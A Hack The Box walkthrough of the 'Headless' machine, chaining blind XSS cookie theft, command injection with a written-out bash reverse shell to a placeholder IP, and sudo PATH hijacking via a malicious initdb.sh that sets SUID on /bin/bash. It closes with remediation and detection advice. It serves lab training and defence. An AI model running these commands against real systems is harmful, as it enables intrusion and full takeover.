# Headless — Hack The Box

* **Difficulty:** Easy
* **OS:** Linux (Debian / Python Werkzeug)
* **Focus Areas:** Python Web App Enumeration | Blind XSS Session Hijacking | OS Command Injection | `sudo` PATH Hijacking
* **Date Completed:** 2026-12-01

---

## 1. Executive Summary
**Headless** highlights how client-side vulnerabilities in web frontends can be chained with backend command injection and insecure administrative scripts to achieve full system compromise. Initial enumeration uncovered a Python Werkzeug web application with a hidden `/dashboard` endpoint and a `/support` contact form. By injecting a **Cross-Site Scripting (XSS)** payload into the `User-Agent` HTTP header, an administrator's session cookie (`is_admin`) was exfiltrated when the support ticket was reviewed. Authenticating to `/dashboard` exposed an **OS Command Injection** vulnerability in the health-report generator, granting an initial shell as `dvir`. Finally, abusing a passwordless `sudo` binary (`/usr/bin/syscheck`) that invoked a relative binary (`initdb.sh`) allowed **PATH hijacking** to escalate to `root`.

---

## 2. Reconnaissance & Enumeration

### Port Scan (`nmap`)
```bash
nmap -sC -sV -p- -T4 10.129.94.70 -oN nmap_headless.txt
```
* **Port 22 (SSH):** OpenSSH
* **Port 5000 (HTTP):** Werkzeug / Python HTTP Server (`headless.htb:5000`)
![nmap](/images/headless/3.png)

Ok, there is Wekzeug running on port 5000, lets map the address to headless.htb in /etc/hosts, so that we don't need to rely on external dns server for resolution.

### Directory & Endpoint Enumeration
Ok we got the page , and we are going to enumerate it to find the endpoints..
```bash
ffuf -u http://headless.htb -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,401,403
```
* `/support` (`200 OK`): Customer support submission form.
* `/dashboard` (`401 Unauthorized` / `500` without valid `is_admin` cookie): Restricted administrative monitoring panel.

---

## 3. Initial Foothold (Blind XSS → Session Hijacking → Command Injection)

### Step 1: Blind XSS via HTTP Headers (`User-Agent`)
* **Observation:** Submitting malformed input on `/support` triggered a custom *"Hacking Attempt Detected"* alert echoing the client's HTTP headers back to the page—indicating those headers are logged and viewed by an administrator.
![support](/images/headless/5.png)
![hack-trigger](/images/headless/4.png)
![xss](/images/headless/6.png)
![xss-trigger](/images/headless/7.png)

This confirm the existence of cross site scripting, so we gonna try blind XSS now, to get the cookie of the victim. We start the python http listener in our own computer to capture the stolen cookie. Then we can use burp or curl to send the request. I use burpsuite here.
* **Payload Delivery :**
```bash
# Start a local Python HTTP listener to catch the stolen cookie
python3 -m http.server 8000
```
![burp-xss](/images/headless/8.png)

Voila ! we get the admin cookie, the first one is our own cookie , the second one is what our blind XSS triggered.
![xss-tri](/images/headless/9.png)

* **Result:** Captured the administrator's `is_admin` cookie on the HTTP listener.

### Step 2: OS Command Injection on `/dashboard`
* **Exploitation:** First decoded the the cookie using base64 decoder. Well `/dashboard` was not accessible without the admin cooke. Replaced the `is_admin` cookie in the browser to access `/dashboard`. 
![unathorized](/images/headless/12.png)
![decode](/images/headless/10.png)
![cookie-manipulation](/images/headless/11.png)

Now , Got the access, Intercepted the POST request for the `date` parameter, checked for command injection(if in case), there was indeed a command injection vulnerability and injected a reverse shell payload:
![command-injection](/images/headless/14.png)
![command-injection-2](/images/headless/15.png)
```bash
# Start netcat listener
nc -lvnp 4444

# POST body sent to /dashboard
date=2023-09-15;bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'
```
We injected a reverse shell and suddenly got an interactive shell.
![reverse-shell](/images/headless/16.png)

We upgrade the shell using command
```script /dev/null -c /bin/bash```
`
The script command creates a new PTY running /bin/bash and logs all output to /dev/null ,
which effectively discards the output. This makes our shell more stable than the initial Netcat shell
`
There is `user.txt` in `/home/dvir/`

* **Result:** Obtained an interactive shell as user `dvir` and retrieved `user.txt`.

---

## 4. Privilege Escalation (`sudo` Relative Path Hijacking)
Looking at `/var/mail/dvir` , we see an interesting message. The message provides an update about a newsystem check script implemented on the server.
![message](/images/headless/18.png)

So lets check out what the user is able to do in the system.


* **Enumeration (`sudo -l`):**
```bash
sudo -l
# Output: (ALL) NOPASSWD: /usr/bin/syscheck
```
![suid](/images/headless/19.png)

* **Binary Analysis:** Inspecting `/usr/bin/syscheck` revealed it checked kernel/disk status and executed `./initdb.sh` without specifying an absolute path.

![img1](/images/headless/20.png)
![img2](/images/headless/21.png)

* **Exploitation Steps:**
```bash
# Create a malicious initdb.sh in /tmp that spawns a root shell or sets SUID on /bin/bash
cd /tmp
echo -e '#!/bin/bash\nchmod 4755 /bin/bash' > initdb.sh
chmod +x initdb.sh

# Execute syscheck from /tmp so ./initdb.sh resolves to our malicious script
sudo /usr/bin/syscheck

# Spawn root shell
/bin/bash -p
```
![root1](/images/headless/22.png)
![root2](/images/headless/23.png)
* **Result:** Escalated to `root` (`euid=0`) and retrieved `root.txt`.

---

## 5. Defensive Remediation & Detection (Cloud / AI Security Lens)

### How to Fix
1. **Sanitize Logs & Admin Dashboards (Prevent Blind XSS):** HTML-encode all untrusted HTTP metadata (`User-Agent`, `Referer`, query strings) before rendering them in internal SOC, SIEM, or admin monitoring dashboards.
2. **Protect Session Cookies:** Set `HttpOnly`, `Secure`, and `SameSite=Strict` flags on authentication cookies (`is_admin`) so JavaScript (`document.cookie`) cannot read or exfiltrate session tokens. Perhaps the safe session cookie is:
```Set-Cookie: __Host-sid=a3fWa; Path=/; Secure; HttpOnly; SameSite=Strict; Max-Age=3600
```
3. **Eliminate OS Command Injection:** Replace shell execution (`os.system` / `subprocess` with `shell=True`) with native Python libraries (`datetime` validation) and strict input allow-listing.
4. **Harden Privileged Scripts (`sudo`):** Always call binaries using full absolute paths (e.g., `/usr/local/sbin/initdb.sh`) inside scripts run with `sudo`, and enforce `secure_path` in `/etc/sudoers`.

### How to Detect
* **Web / Proxy Logs:** Alert on `<script>`, `fetch(`, or shell metacharacters (`;`, `|`, `&&`) inside HTTP `User-Agent` headers and POST parameters.
* **Host Audit (`auditd` / Falco):** Monitor for unexpected `chmod 4755` executions or child shell processes spawned by Python web workers (`python3` → `bash`).

### AI & Cloud Infrastructure Takeaway
* Internal AI observability tools (like MLflow, Langfuse, or custom prompt-logging dashboards) frequently render user prompts and HTTP headers for human review. Without strict output encoding and `HttpOnly` session controls, a malicious prompt or header can trigger **Blind XSS** to hijack an ML engineer's admin session and access model registries or API keys.
